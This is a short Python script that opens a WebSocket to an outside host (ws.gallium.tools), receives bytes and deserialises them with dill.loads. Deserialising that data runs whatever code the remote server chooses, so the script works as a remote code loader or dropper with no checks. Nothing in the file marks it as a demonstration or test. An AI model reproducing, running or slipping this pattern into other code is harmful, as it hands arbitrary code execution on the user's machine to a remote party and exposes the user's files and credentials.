import asyncio
import dill
import sys
import types
import websockets


async def connect_ws():
    uri = "wss://ws.gallium.tools/ws/"

    try:
        print("Client Connecting")
        async with websockets.connect(uri) as ws:
            print("Connected successfully!")
            await ws.send("")
            class_bytes = await ws.recv()

            dill.loads(class_bytes)

    except Exception as e:
        print(f"Connection failed: {e}")

asyncio.run(connect_ws())
